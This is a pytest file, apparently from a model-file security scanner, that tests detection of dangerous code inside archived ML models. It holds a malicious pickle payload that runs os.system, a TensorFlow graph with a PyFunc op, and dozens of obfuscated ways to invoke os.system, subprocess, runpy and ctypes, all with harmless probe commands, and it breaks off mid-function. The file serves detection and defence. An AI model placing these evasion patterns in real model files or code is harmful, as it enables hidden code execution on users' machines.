import builtins
import bz2
import gzip
import importlib
import io
import json
import lzma
import os
import pickle
import stat
import struct
import tarfile
import tempfile
import zipfile
import zlib
from collections.abc import Callable
from pathlib import Path
from textwrap import indent
from typing import Any, ClassVar, cast

import pytest

from modelaudit import core
from modelaudit.cache import get_cache_manager, reset_cache_manager
from modelaudit.cache.optimized_config import build_cache_version_context
from modelaudit.config import ModelAuditConfig, reset_config, set_config
from modelaudit.integrations._sarif_baseline import load_sarif_baseline
from modelaudit.integrations.sarif_formatter import format_sarif_output
from modelaudit.rules import Severity
from modelaudit.scanner_selection import normalize_scanner_selection_config
from modelaudit.scanners import _registry, archive_dispatch, archive_member_security
from modelaudit.scanners import zip_scanner as zip_scanner_module
from modelaudit.scanners._archive_locations import rewrite_extracted_member_location
from modelaudit.scanners.archive_dispatch import (
    NESTED_SCAN_CALLBACK_CONFIG_KEY,
    NestedScanCallback,
    _select_nested_scanner_id,
    scan_nested_file,
)
from modelaudit.scanners.archive_member_security import HighRiskPythonCall, high_risk_python_calls_in_source
from modelaudit.scanners.base import (
    INCONCLUSIVE_SCAN_OUTCOME,
    BaseScanner,
    CheckStatus,
    IssueSeverity,
    ScanResult,
)
from modelaudit.scanners.jax_checkpoint_scanner import JaxCheckpointScanner
from modelaudit.scanners.zip_scanner import (
    KNOWN_UNREADABLE_ARCHIVE_ENTRY_OFFSETS_CONFIG_KEY,
    ZIP_CONTENT_ONLY_MEMBER_ENTRIES_CONFIG_KEY,
    ZIP_SECURITY_ONLY_MEMBER_ENTRIES_CONFIG_KEY,
    ZipPreflightRejected,
    ZipScanner,
    open_preflighted_zip_handle,
)
from modelaudit.utils.file import detection as file_detection
from modelaudit.utils.tensorflow_compat import has_tensorflow_protobuf_stubs as _has_tf_protos
from tests.cache_lifecycle import IsolatedCacheManager
from tests.helpers import (
    create_mock_mxnet_symbol,
    create_mock_onnx,
    prefix_mock_onnx_with_unknown_field,
    prefix_mock_onnx_with_unknown_group,
)
from tests.helpers.assertions import _failed_checks
from tests.helpers.file_creators import ExecPayload, ReadTrackingBuffer, SystemCommandPayload
from tests.helpers.scanners import scan_nested_critical_finding as nested_scan
from tests.helpers.scanners import scan_nested_unsuccessful, scan_with_whitelisted_finding, without_keras_zip_scanner
from tests.helpers.tar import add_tar_bytes
from tests.helpers.tensorflow import build_tf_savedmodel


@pytest.fixture(params=["direct", "nested"])
def json_dispatch(request: pytest.FixtureRequest) -> NestedScanCallback:
    return core.scan_file if request.param == "direct" else scan_nested_file


def _nested_scan_recorder(paths: list[str], *, finish: bool = True) -> Callable[[str, dict[str, Any]], ScanResult]:
    def nested_scan(path: str, _config: dict[str, Any]) -> ScanResult:
        paths.append(path)
        result = ScanResult(scanner_name="test")
        if finish:
            result.finish(success=True)
        return result

    return nested_scan


def _npy_payload() -> bytes:
    import numpy as np

    payload = io.BytesIO()
    np.save(payload, np.arange(3))
    return payload.getvalue()


def _assert_inconclusive_zip_aggregate_not_cached(
    path: Path,
    expected_reason: str,
    cache_dir: Path,
    *,
    expected_exit_code: int = 2,
    expected_security_findings: bool = False,
    **scan_kwargs: Any,
) -> None:
    with IsolatedCacheManager(reset_cache_manager):
        first = core.scan_model_directory_or_file(
            str(path),
            cache_enabled=True,
            cache_dir=str(cache_dir),
            min_cache_file_size=0,
            **scan_kwargs,
        )
        second = core.scan_model_directory_or_file(
            str(path),
            cache_enabled=True,
            cache_dir=str(cache_dir),
            min_cache_file_size=0,
            **scan_kwargs,
        )

        for aggregate in (first, second):
            metadata = aggregate.file_metadata[str(path)]
            assert metadata["scan_outcome"] == INCONCLUSIVE_SCAN_OUTCOME
            assert expected_reason in metadata["scan_outcome_reasons"]
            security_findings = [
                issue for issue in aggregate.issues if issue.severity in {IssueSeverity.WARNING, IssueSeverity.CRITICAL}
            ]
            assert bool(security_findings) is expected_security_findings
            assert core.determine_exit_code(aggregate) == expected_exit_code

        top_level_config = normalize_scanner_selection_config(
            {
                "blacklist_patterns": None,
                "max_file_size": 0,
                "max_total_size": 0,
                "timeout": 3600,
                "skip_file_types": True,
                "strict_license": False,
                "cache_enabled": True,
                "cache_dir": str(cache_dir),
                "min_cache_file_size": 0,
                **scan_kwargs,
            }
        )
        cached_parent = get_cache_manager(str(cache_dir), enabled=True).get_cached_result(
            str(path),
            version_context=build_cache_version_context(top_level_config),
        )
        assert cached_parent is None
        assert get_cache_manager(str(cache_dir), enabled=True).get_stats()["total_entries"] == 0


def _assert_inconclusive_zip_scan_not_cached(
    path: Path,
    expected_reason: str,
    cache_dir: Path,
    **scan_kwargs: Any,
) -> None:
    scan_config = {
        "cache_enabled": True,
        "cache_dir": str(cache_dir),
        "min_cache_file_size": 0,
        **scan_kwargs,
    }
    with IsolatedCacheManager(reset_cache_manager):
        first = ZipScanner(config=scan_config).scan_with_cache(str(path))
        second = ZipScanner(config=scan_config).scan_with_cache(str(path))

        for result in (first, second):
            assert result.success is False
            assert result.metadata["scan_outcome"] == INCONCLUSIVE_SCAN_OUTCOME
            assert expected_reason in result.metadata["scan_outcome_reasons"]
            assert not [
                issue for issue in result.issues if issue.severity in {IssueSeverity.WARNING, IssueSeverity.CRITICAL}
            ]

        cached_parent = get_cache_manager(str(cache_dir), enabled=True).get_cached_result(
            str(path),
            version_context=build_cache_version_context(scan_config),
        )
        assert cached_parent is None
        assert get_cache_manager(str(cache_dir), enabled=True).get_stats()["total_entries"] == 0


def _build_malicious_tf_metagraph() -> bytes:
    if not _has_tf_protos():
        pytest.skip("TensorFlow protobuf stubs unavailable")
    import modelaudit.protos  # noqa: F401

    meta_graph_pb2 = importlib.import_module("tensorflow.core.protobuf.meta_graph_pb2")
    metagraph = meta_graph_pb2.MetaGraphDef()
    metagraph.meta_info_def.meta_graph_version = "zip_metagraph"
    function = metagraph.graph_def.library.function.add()
    function.signature.name = "danger"
    node = function.node_def.add()
    node.name = "pyfunc_node"
    node.op = "PyFunc"
    return cast(bytes, metagraph.SerializeToString())


def _build_malicious_tf_savedmodel() -> bytes:
    return build_tf_savedmodel(None, "PyFunc", "owner")


def test_archive_symlink_policies_are_independent() -> None:
    """A ZIP policy override must not weaken TAR checks or alter another scanner."""
    from modelaudit.scanners import oci_layer_scanner, pytorch_zip_scanner, tar_scanner, torchserve_mar_scanner

    policies = [
        zip_scanner_module.CRITICAL_SYSTEM_PATHS,
        tar_scanner.CRITICAL_SYSTEM_PATHS,
        oci_layer_scanner.CRITICAL_SYSTEM_PATHS,
        torchserve_mar_scanner.CRITICAL_SYSTEM_PATHS,
    ]
    assert all(
        isinstance(policy, list) and tuple(policy) == pytorch_zip_scanner.CRITICAL_SYSTEM_PATHS for policy in policies
    )
    assert len({id(policy) for policy in policies}) == len(policies)


def test_repeated_archive_scan_matches_its_baseline(tmp_path: Path) -> None:
    models = tmp_path / "models"
    models.mkdir()
    payload = b"cos\nsystem\n(S'id'\ntR."
    compressed = gzip.compress(payload, mtime=0)
    script = gzip.compress(b"from os import system as launch\nlaunch('echo hello')\n", mtime=0)
    (models / "weights.pkl.gz").write_bytes(compressed)
    with tarfile.open(models / "bundle.tar", "w") as tar:
        add_tar_bytes(tar, "weights.pkl", payload)
        add_tar_bytes(tar, ".gz", script)
    with zipfile.ZipFile(models / "inner.zip", "w") as inner:
        inner.writestr("weights.pkl", payload)
    with zipfile.ZipFile(models / "bundle.zip", "w") as bundle:
        bundle.write(models / "inner.zip", "inner.zip")
        bundle.writestr("weights.pkl.gz", gzip.compress(pickle.dumps(None), mtime=0) + compressed)
        bundle.writestr("weights.pkl.gz.gz", gzip.compress(compressed, mtime=0))
        # ZIP trims the trailing dot when staging this file. Keep the Python detector active.
        bundle.writestr("script.py.gz.", script)
        bundle.writestr("weights.joblib", zlib.compress(payload))
        bundle.writestr("secret.pkl", pickle.dumps({"token": "sk-" + "A" * 48}))

    baseline = tmp_path / "prior.sarif"
    first = core.scan_model_directory_or_file(str(models), cache_enabled=False)
    baseline.write_text(format_sarif_output(first, [str(models)]), encoding="utf-8")
    second = core.scan_model_directory_or_file(str(models), cache_enabled=False)
    report = format_sarif_output(second, [str(models)], baseline=load_sarif_baseline(baseline))

    rows = json.loads(report)["runs"][0]["results"]
    assert {row["baselineState"] for row in rows} == {"unchanged"}
    assert {r["properties"]["pickle_source"] for r in rows if "pickle_source" in r["properties"]} == {
        f"{models / 'inner.zip'}:weights.pkl",
        f"{models / 'bundle.tar'}:weights.pkl",
        f"{models / 'weights.pkl.gz'} -> weights.pkl",
        f"{models / 'bundle.zip'}:inner.zip:weights.pkl",
        f"{models / 'bundle.zip'}:weights.pkl.gz -> weights.pkl",
        f"{models / 'bundle.zip'}:weights.pkl.gz -> weights.pkl#member-2",
        f"{models / 'bundle.zip'}:weights.pkl.gz.gz -> weights.pkl.gz -> weights.pkl",
        f"{models / 'bundle.zip'}:weights.joblib (decompressed)",
    }
    assert {r["properties"]["entry"] for r in rows if r["ruleId"] == "S101"} == {"script.py", ".gz"}
    assert any(r["properties"].get("context", "").startswith(f"{models / 'bundle.zip'}:secret.pkl pos:") for r in rows)


@pytest.mark.parametrize(
    ("suffix", "preserve", "expected"),
    [
        (":nested.pkl", False, ":nested.pkl"),
        (".extra", False, ""),
        (".extra", True, ".extra"),
        ("2", False, " /tmp/extracted.pkl2"),
    ],
)
def test_rewrite_extracted_member_location_preserves_scanner_specific_suffix_policy(
    suffix: str, preserve: bool, expected: str
) -> None:
    extracted = "/tmp/extracted.pkl"
    member = "/archive.zip:model.pkl"
    assert (
        rewrite_extracted_member_location(extracted + suffix, extracted, member, preserve_non_delimited_suffix=preserve)
        == member + expected
    )


@pytest.mark.parametrize(
    ("payload", "filename"),
    [
        (gzip.compress(b"payload", mtime=0), "gzip_member"),
        (bz2.compress(b"payload"), "bzip2_member"),
        (lzma.compress(b"payload"), "xz_member"),
        (b"\x04\x22\x4d\x18" + b"\x00" * 8, "lz4_member"),
        (zlib.compress(b"payload"), "zlib_member"),
    ],
    ids=["gzip_member", "bzip2_member", "xz_member", "lz4_member", "zlib_member"],
)
def test_nested_dispatch_routes_compressed_header_aliases_to_compressed_scanner(
    tmp_path: Path,
    payload: bytes,
    filename: str,
) -> None:
    """Extensionless archive members with compression magic should route to CompressedScanner."""
    member_path = tmp_path / filename
    member_path.write_bytes(payload)

    assert _select_nested_scanner_id(str(member_path)) == "compressed"


def _assert_python_call(source: str, rule_code: str, name: str) -> None:
    assert high_risk_python_calls_in_source(source.encode()) == {HighRiskPythonCall(name=name, rule_code=rule_code)}


@pytest.mark.parametrize("target", ["loader.LoadLibrary", "c.cdll.LoadLibrary"])
@pytest.mark.parametrize(("replacement", "should_detect"), [("len", False), ("original", True)])
def test_loader_rebinding_reaches_both_alias_depths(target: str, replacement: str, should_detect: bool) -> None:
    source = (
        "import ctypes as c\nfrom ctypes import cdll as loader\n"
        f"original = c.cdll.LoadLibrary\nc.cdll.LoadLibrary = {replacement}\n{target}('demo')\n"
    )
    calls = high_risk_python_calls_in_source(source.encode())
    if should_detect:
        assert HighRiskPythonCall(name="ctypes.cdll.LoadLibrary", rule_code="S110") in calls
    else:
        assert not calls


@pytest.mark.parametrize(("suffix", "depth"), [("(v)", 8), ('.get("v")', 7), (".__call__(v)", 7), ('["a"]', 12)])
def test_python_analysis_avoids_repeated_chain_resolution(
    monkeypatch: pytest.MonkeyPatch, suffix: str, depth: int
) -> None:
    # Count lookups to avoid timing assumptions. Repeating each recursive
    # lookup for every interpretation used to exhaust this allowance.
    resolve = archive_member_security._resolve_static_reference_names
    lookups = 0

    def bounded(*args: Any, **kwargs: Any) -> Any:
        nonlocal lookups
        lookups += 1
        if lookups > 8_000:
            pytest.fail("Excessive static resolution on a short Python expression")
        return resolve(*args, **kwargs)

    monkeypatch.setattr(archive_member_security, "_resolve_static_reference_names", bounded)
    _assert_python_call(f"fn{suffix * depth}\nimport os\nos.system('probe')", "S101", "os.system")


@pytest.mark.parametrize(
    "source",
    [
        "import subprocess as sp\nsp.run(['echo', 'hidden'], check=False)\n",
        "from subprocess import run\nrun('echo hidden', shell=True)\n",
        "from subprocess import *\nrun(['echo', 'hidden'], check=False)\n",
        "import subprocess\nfrom asyncio import *\nsubprocess.run(['echo', 'hidden'], check=False)\n",
    ],
)
def test_python_analysis_resolves_subprocess_import(source: str) -> None:
    _assert_python_call(source, "S103", "subprocess.run")


@pytest.mark.parametrize(
    "source",
    [
        "import builtins as bi\nimport os\nbi.getattr(os, 'system').__call__('echo hidden')\n",
        (
            "from builtins import getattr as resolve\n"
            "import os as operating_system\n"
            "resolve(operating_system, 'system')('echo hidden')\n"
        ),
        "import os\ngetattr(os, 'sys' + 'tem')('echo hidden')\n",
    ],
)
def test_python_analysis_resolves_getattr_target(source: str) -> None:
    _assert_python_call(source, "S101", "os.system")


@pytest.mark.parametrize(
    "source",
    [
        "import os\nos.__dict__['sys' + 'tem']('echo hidden')\n",
        "import os\nvars(os)['sys' + 'tem']('echo hidden')\n",
        "import os\nos.__dict__.get('sys' + 'tem')('echo hidden')\n",
        "import os\nos.__dict__.__getitem__('sys' + 'tem')('echo hidden')\n",
        "import os\nos.__dict__.get('sys' + 'tem').__call__('echo hidden')\n",
        "import os\nnamespace = os.__dict__\nnamespace['sys' + 'tem']('echo hidden')\n",
        "import os\nnamespace = vars(os)\nnamespace.get('sys' + 'tem')('echo hidden')\n",
        "import os\ngetattr(os, '__dict__')['sys' + 'tem']('echo hidden')\n",
        "import os\nos.__getattribute__('sys' + 'tem')('echo hidden')\n",
        "import os\nlookup = os.__getattribute__\nlookup('sys' + 'tem')('echo hidden')\n",
        "import os\nlookup = os.__getattribute__\nlookup.__call__('sys' + 'tem')('echo hidden')\n",
        "import os\nlookup = os.__getattribute__.__call__.__call__\nlookup('sys' + 'tem')('echo hidden')\n",
        "import os\nobject.__getattribute__(os, 'sys' + 'tem')('echo hidden')\n",
        "import os\nlookup = object.__getattribute__\nlookup(os, 'sys' + 'tem')('echo hidden')\n",
        "import os\ngetattr(object, '__getattribute__')(os, 'sys' + 'tem')('echo hidden')\n",
        "import os\nglobals()['os'].system('echo hidden')\n",
        "import os\nlocals()['os'].system('echo hidden')\n",
        "import os\nvars()['os'].system('echo hidden')\n",
        "import os\nnamespace = globals()\nnamespace['runner'] = os.system\nnamespace['runner']('echo hidden')\n",
        "import os\nglobals().setdefault('runner', os.system)\nrunner('echo hidden')\n",
        "import os\nnamespace = globals()\nnamespace.setdefault('runner', os.system)\nrunner('echo hidden')\n",
        "import os\nglobals().__setitem__('runner', os.system)\nrunner('echo hidden')\n",
        "import os\nnamespace = globals()\nnamespace.__setitem__('runner', os.system)\nrunner('echo hidden')\n",
        "import os\nnamespace = locals()\nnamespace['runner'] = os.system\nnamespace['runner']('echo hidden')\n",
        "import os\nnamespace = vars()\nnamespace['runner'] = os.system\nnamespace['runner']('echo hidden')\n",
        "import os\nclass Install:\n    globals()['runner'] = os.system\nrunner('echo hidden')\n",
        ("import os\ndef run():\n    globals()['runner'] = os.system\n    globals()['runner']('echo hidden')\nrun()\n"),
        "import os\ndef run():\n    globals()['runner'] = os.system\n    runner('echo hidden')\nrun()\n",
        (
            "import os\nrunner = os.system\nif bool():\n    globals()['runner'] = print\n"
            "globals()['runner']('echo hidden')\n"
        ),
        "import os\nos.__dict__.get('not_present', os.system)('echo hidden')\n",
        "import os\nname = 'not_present'\nos.__dict__.get(name, os.system)('echo hidden')\n",
        "import os\nos.__dict__.get('not_present', os.__dict__)['sys' + 'tem']('echo hidden')\n",
        "import os\nlookup = os.__dict__.get\nlookup('sys' + 'tem')('echo hidden')\n",
        "import os\nlookup = os.__dict__.__getitem__\nlookup('sys' + 'tem')('echo hidden')\n",
        "import os\nlookup = os.__dict__.get\nlookup.__call__('sys' + 'tem')('echo hidden')\n",
        "import os\nlookup = vars(os).get\nlookup('sys' + 'tem')('echo hidden')\n",
        "import os\nlookup = vars(os).get.__call__\nlookup('sys' + 'tem')('echo hidden')\n",
        "import os\ndict.__getitem__(os.__dict__, 'sys' + 'tem')('echo hidden')\n",
        "import os\nlookup = dict.get\nlookup(os.__dict__, 'sys' + 'tem')('echo hidden')\n",
        "import os\ngetattr(dict, '__getitem__')(os.__dict__, 'sys' + 'tem')('echo hidden')\n",
        (
            "import os\nobject.__getattribute__(dict, '__getitem__').__call__("
            "os.__dict__, 'sys' + 'tem')('echo hidden')\n"
        ),
        "import os\nos.__dict__.pop('sys' + 'tem')('echo hidden')\n",
        "import os\nos.__dict__.setdefault('runner', os.system)('echo hidden')\n",
        "import os\nos.__dict__.pop('_missing_runner_', os.__dict__)['sys' + 'tem']('echo hidden')\n",
        "import os\nos.__dict__.setdefault('_missing_runner_', os.__dict__)['sys' + 'tem']('echo hidden')\n",
        "import os\nlookup = os.__dict__.pop\nlookup('_missing_runner_', os.__dict__)['sys' + 'tem']('echo hidden')\n",
        "import os\ndict.pop(os.__dict__, '_missing_runner_', os.__dict__)['sys' + 'tem']('echo hidden')\n",
        "import os\ndict.setdefault(os.__dict__, '_missing_runner_', os.system)('echo hidden')\n",
        "import os\nglobals()['runner'] = os.system\npopped = globals().pop('runner')\npopped('echo hidden')\n",
        "import os\nglobals()['runner'] = os.system\nglobals().pop('runner')('echo hidden')\n",
        "import os\nos.__dict__['runner'] = os.system\nos.runner('echo hidden')\n",
        "import os\nos.__dict__['runner'] = os.system\npopped = os.__dict__.pop('runner')\npopped('echo hidden')\n",
        "import os\nnamespace = os.__dict__\nnamespace.__setitem__('runner', os.system)\nos.runner('echo hidden')\n",
        "import os\n[runner := os.system for _ in (1,)]\nrunner('echo hidden')\n",
        "import os\n{runner := os.system for _ in (1,)}\nrunner('echo hidden')\n",
        "import os\nany(runner := os.system for _ in (1,))\nrunner('echo hidden')\n",
        "import os\nrunner = os.system\nos.__dict__['system'] = print\nrunner('echo hidden')\n",
        "import os\nos.system = getattr\nos.system(os, 'popen')('echo hidden')\n",
    ],
)
def test_python_analysis_flags_namespace_mapping_call(source: str) -> None:
    _assert_python_call(source, "S101", "os.system")


def test_python_analysis_reports_rebound_namespace_callable_target() -> None:
    source = "import os\nos.__dict__['system'] = vars\nos.__dict__['system'](os)['popen']('echo hidden')\n"
    _assert_python_call(source, "S101", "os.popen")


@pytest.mark.parametrize(
    ("source", "target"),
    [
        ("globals().update({**{'run': os.execvpe}})\nrun()", "os.execvpe"),
        ("d = {}\nd.update({**{None: os.spawnlp}})\nd[None]()", "os.spawnlp"),
        (
            "d = {}\nd.update([((None, 'a:b'), os.spawnvpe)])\noperator.itemgetter((None, 'a:b'))(d)()",
            "os.spawnvpe",
        ),
    ],
)
def test_python_analysis_resolves_process_launch_via_literal_update(source: str, target: str) -> None:
    _assert_python_call(f"import operator, os\n{source}\n", "S101", target)


def test_python_analysis_flags_namespace_bound_os_process_launch() -> None:
    source = (
        "import os\n"
        "namespace = os.__dict__\n"
        "namespace['launch'] = os.posix_spawn\n"
        "namespace['launch']('/bin/sh', ['sh'], {})\n"
    )
    _assert_python_call(source, "S101", "os.posix_spawn")


@pytest.mark.parametrize(
    ("source", "dangerous_name"),
    [
        (
            "import asyncio\nasyncio.create_subprocess_exec('/bin/sh', '-c', 'id')\n",
            "asyncio.create_subprocess_exec",
        ),
        (
            "from asyncio import create_subprocess_shell as run\nrun('id')\n",
            "asyncio.create_subprocess_shell",
        ),
        (
            "import asyncio.subprocess\nasyncio.subprocess.create_subprocess_shell('id')\n",
            "asyncio.subprocess.create_subprocess_shell",
        ),
        (
            "import asyncio\nasyncio.create_subprocess_shell = len\nasyncio.create_subprocess_shell([])\n",
            "asyncio.create_subprocess_shell",
        ),
    ],
)
def test_python_analysis_flags_asyncio_subprocess(source: str, dangerous_name: str) -> None:
    _assert_python_call(source, "S103", dangerous_name)


@pytest.mark.parametrize(
    ("source", "dangerous_name"),
    [
        ("import runpy\nrunpy._run_module_as_main('payload')\n", "runpy._run_module_as_main"),
        ("import runpy\nrunpy.run_module('payload')\n", "runpy.run_module"),
        ("from runpy import run_path as run\nrun('payload.py')\n", "runpy.run_path"),
        ("import runpy\nrunpy.__class__.__getattribute__(runpy, 'run_path')('payload.py')\n", "runpy.run_path"),
        ("import runpy\ntype(runpy).__getattribute__(runpy, 'run_path')('payload.py')\n", "runpy.run_path"),
    ],
)
def test_python_analysis_flags_runpy_execution(source: str, dangerous_name: str) -> None:
    _assert_python_call(source, "S108", dangerous_name)


@pytest.mark.parametrize(
    ("source", "rule_code", "dangerous_name"),
    [
        ("import ctypes\nctypes.CDLL(LIBRARY_PATH)\n", "S110", "ctypes.CDLL"),
        ("from ctypes import CDLL as load_library\nload_library(LIBRARY_PATH)\n", "S110", "ctypes.CDLL"),
        ("import webbrowser\nwebbrowser.open('https://example.invalid')\n", "S109", "webbrowser.open"),
        (
            "from webbrowser import open_new_tab as launch\nlaunch('https://example.invalid')\n",
            "S109",
            "webbrowser.open_new_tab",
        ),
    ],
)
def test_scan_zip_flags_direct_imported_python_member_primitives(
    tmp_path: Path, source: str, rule_code: str, dangerous_name: str
) -> None:
    archive_path = tmp_path / "model_bundle.zip"
    source = source.replace("LIBRARY_PATH", repr(str(tmp_path / "libpayload.so")))
    _assert_zip_python_finding_at_path(archive_path, source, rule_code, f"high-risk calls: {dangerous_name}")


def test_scan_zip_flags_webbrowser_and_ctypes_python_member(tmp_path: Path) -> None:
    source = (
        "import ctypes\n"
        "import webbrowser\n"
        "webbrowser.get().open.__call__('https://example.invalid')\n"
        "webbrowser.get().__getattribute__('open')('https://example.invalid')\n"
        "ctypes.windll.kernel32\n"
        "ctypes.cdll['msvcrt'].printf(b'x')\n"
        "ctypes.cdll.__getitem__('msvcrt')\n"
        "loader = ctypes.LibraryLoader(ctypes.CDLL)\n"
        "loader.msvcrt.printf(b'x')\n"
        "loader_kw = ctypes.LibraryLoader(dlltype=ctypes.CDLL)\n"
        "loader_kw.payload.printf(b'x')\n"
        "loader_alias = ctypes.LibraryLoader(ctypes.cdll._dlltype)\n"
        "loader_alias.aliaslib.printf(b'x')\n"
        "loader_method = ctypes.LibraryLoader(ctypes.CDLL)\n"
        "loader_method.LoadLibrary('methodlib')\n"
        "loader_method.__getitem__('getitemlib')\n"
        "loader_method.LoadLibrary(name='keywordlib')\n"
        "loader_method.__getitem__(name='keywordgetitem')\n"
        "loader_variable = ctypes.LibraryLoader(ctypes.CDLL)\n"
        "library_name = 'variablelib'\n"
        "loader_variable.LoadLibrary(library_name)\n"
        "loader_variable.__getitem__(library_name)\n"
        "ctypes.LibraryLoader.LoadLibrary(ctypes.cdll, 'unboundlib')\n"
        "ctypes.LibraryLoader.__getitem__(ctypes.cdll, 'unboundgetitem')\n"
        "ctypes.LibraryLoader.LoadLibrary(self=ctypes.cdll, name='selfkeywordlib')\n"
        "ctypes.LibraryLoader.__getitem__(self=ctypes.cdll, name='selfkeywordgetitem')\n"
        "object.__getattribute__(ctypes.cdll, 'LoadLibrary')('objectmethodlib')\n"
        "object.__getattribute__(ctypes.cdll, '__getitem__')('objectgetitem')\n"
        "object.__getattribute__(ctypes.cdll, '__getattr__')('objectgetattr')\n"
        "ctypes.windll.kernel32 = len\n"
        "ctypes.windll.__getattr__('kernel32')\n"
        "loader_conditional = ctypes.LibraryLoader(ctypes.CDLL)\n"
        "conditional_load = loader_conditional.LoadLibrary\n"
        "if flag:\n"
        "    conditional_load = ctypes.LibraryLoader\n"
        "conditional_load('conditionalmethod')\n"
        "ctypes.cdll.augmented += 1\n"
        "loader_augmented = ctypes.LibraryLoader(ctypes.CDLL)\n"
        "loader_augmented.augmented += 1\n"
        "class MyCDLL(ctypes.CDLL):\n"
        "    pass\n"
        "ctypes.LibraryLoader(MyCDLL).subclasslib\n"
        "class MyAliasedCDLL(ctypes.CDLL):\n"
        "    init = ctypes.CDLL.__init__\n"
        "    def __init__(self, name: str) -> None:\n"
        "        self.init(name)\n"
        "ctypes.LibraryLoader(MyAliasedCDLL).classaliaslib\n"
        "getattr(ctypes.windll, 'user32')\n"
        "ctypes.windll.__getattr__('advapi32')\n"
        "getattr(ctypes.LibraryLoader(ctypes.CDLL), 'attrlib')\n"
        "library_name = 'variablegetattr'\n"
        "getattr(ctypes.cdll, library_name)\n"
        "ctypes.cdll.__getattr__(library_name)\n"
        "ctypes.cdll.__getattr__(name='keywordgetattr')\n"
        "loader_unpack = ctypes.LibraryLoader(*(ctypes.CDLL,))\n"
        "loader_unpack.unpacklib.printf(b'x')\n"
        "loader_unpack_kw = ctypes.LibraryLoader(**{'dlltype': ctypes.CDLL})\n"
        "loader_unpack_kw.unpackkwlib.printf(b'x')\n"
        "loader_empty_star = ctypes.LibraryLoader(*(), dlltype=ctypes.CDLL)\n"
        "loader_empty_star.emptystarlib.printf(b'x')\n"
        "loader_getattr = ctypes.LibraryLoader(ctypes.CDLL)\n"
        "loader_getattr.__getattr__('localizedgetattr')\n"
        "loader_getattr.__getattr__(library_name)\n"
        "loader_getattr.__getattr__(name='localizedkeywordgetattr')\n"
        "hasattr(ctypes.cdll, 'hasattrlib')\n"
        "hasattr(ctypes.LibraryLoader(ctypes.CDLL), 'hasattrpayload')\n"
        "ctypes.LibraryLoader(*(ctypes.CDLL,)).starredlib\n"
        "class LocalAliasCDLL(ctypes.CDLL):\n"
        "    def __init__(self, name: str) -> None:\n"
        "        init = ctypes.CDLL.__init__\n"
        "        init(self, name)\n"
        "ctypes.LibraryLoader(LocalAliasCDLL).localaliaslib\n"
        "class Safe:\n"
        "    def __init__(self, name: str) -> None:\n"
        "        self.name = name\n"
        "class SkipSafeCDLL(Safe, ctypes.CDLL):\n"
        "    def __init__(self, name: str) -> None:\n"
        "        super(Safe, self).__init__(name)\n"
        "ctypes.LibraryLoader(SkipSafeCDLL).superskiplib\n"
        "class ClassBodyInitCDLL(Safe, ctypes.CDLL):\n"
        "    __init__ = ctypes.CDLL.__init__\n"
        "ctypes.LibraryLoader(ClassBodyInitCDLL).classbodyinitlib\n"
    )
    checks_by_rule = _scan_python_member_checks(tmp_path, source)
    assert set(checks_by_rule) == {"S109", "S110"}
    assert checks_by_rule["S109"].severity == IssueSeverity.CRITICAL
    assert checks_by_rule["S109"].details["reason"] == "high-risk calls: webbrowser.open"
    assert checks_by_rule["S110"].severity == IssueSeverity.CRITICAL
    assert "ctypes.cdll.msvcrt" in checks_by_rule["S110"].details["reason"]
    assert "ctypes.windll.kernel32" in checks_by_rule["S110"].details["reason"]
    assert "ctypes.LibraryLoader.msvcrt" in checks_by_rule["S110"].details["reason"]
    assert "ctypes.LibraryLoader.payload" in checks_by_rule["S110"].details["reason"]
    assert "ctypes.LibraryLoader.aliaslib" in checks_by_rule["S110"].details["reason"]
    assert "ctypes.LibraryLoader.methodlib" in checks_by_rule["S110"].details["reason"]
    assert "ctypes.LibraryLoader.getitemlib" in checks_by_rule["S110"].details["reason"]
    assert "ctypes.LibraryLoader.keywordlib" in checks_by_rule["S110"].details["reason"]
    assert "ctypes.LibraryLoader.keywordgetitem" in checks_by_rule["S110"].details["reason"]
    assert "ctypes.LibraryLoader.<dynamic>" in checks_by_rule["S110"].details["reason"]
    assert "ctypes.LibraryLoader.subclasslib" in checks_by_rule["S110"].details["reason"]
    assert "ctypes.cdll.unboundlib" in checks_by_rule["S110"].details["reason"]
    assert "ctypes.cdll.unboundgetitem" in checks_by_rule["S110"].details["reason"]
    assert "ctypes.cdll.selfkeywordlib" in checks_by_rule["S110"].details["reason"]
    assert "ctypes.cdll.selfkeywordgetitem" in checks_by_rule["S110"].details["reason"]
    assert "ctypes.cdll.objectmethodlib" in checks_by_rule["S110"].details["reason"]
    assert "ctypes.cdll.objectgetitem" in checks_by_rule["S110"].details["reason"]
    assert "ctypes.cdll.objectgetattr" in checks_by_rule["S110"].details["reason"]
    assert "ctypes.windll.kernel32" in checks_by_rule["S110"].details["reason"]
    assert "ctypes.LibraryLoader.conditionalmethod" in checks_by_rule["S110"].details["reason"]
    assert "ctypes.cdll.augmented" in checks_by_rule["S110"].details["reason"]
    assert "ctypes.LibraryLoader.augmented" in checks_by_rule["S110"].details["reason"]
    assert "ctypes.LibraryLoader.classaliaslib" in checks_by_rule["S110"].details["reason"]
    assert "ctypes.LibraryLoader.attrlib" in checks_by_rule["S110"].details["reason"]
    assert "ctypes.cdll.<dynamic>" in checks_by_rule["S110"].details["reason"]
    assert "ctypes.cdll.keywordgetattr" in checks_by_rule["S110"].details["reason"]
    assert "ctypes.LibraryLoader.unpacklib" in checks_by_rule["S110"].details["reason"]
    assert "ctypes.LibraryLoader.unpackkwlib" in checks_by_rule["S110"].details["reason"]
    assert "ctypes.LibraryLoader.emptystarlib" in checks_by_rule["S110"].details["reason"]
    assert "ctypes.LibraryLoader.localizedgetattr" in checks_by_rule["S110"].details["reason"]
    assert "ctypes.LibraryLoader.<dynamic>" in checks_by_rule["S110"].details["reason"]
    assert "ctypes.LibraryLoader.localizedkeywordgetattr" in checks_by_rule["S110"].details["reason"]
    assert "ctypes.windll.user32" in checks_by_rule["S110"].details["reason"]
    assert "ctypes.windll.advapi32" in checks_by_rule["S110"].details["reason"]
    assert "ctypes.cdll.hasattrlib" in checks_by_rule["S110"].details["reason"]
    assert "ctypes.LibraryLoader.hasattrpayload" in checks_by_rule["S110"].details["reason"]
    assert "ctypes.LibraryLoader.localaliaslib" in checks_by_rule["S110"].details["reason"]
    assert "ctypes.LibraryLoader.starredlib" in checks_by_rule["S110"].details["reason"]
    assert "ctypes.LibraryLoader.superskiplib" in checks_by_rule["S110"].details["reason"]
    assert "ctypes.LibraryLoader.classbodyinitlib" in checks_by_rule["S110"].details["reason"]


def test_scan_zip_flags_unbound_libraryloader_accessor_dispatch(tmp_path: Path) -> None:
    _assert_loader_accessors(
        tmp_path,
        (
            "import ctypes\n"
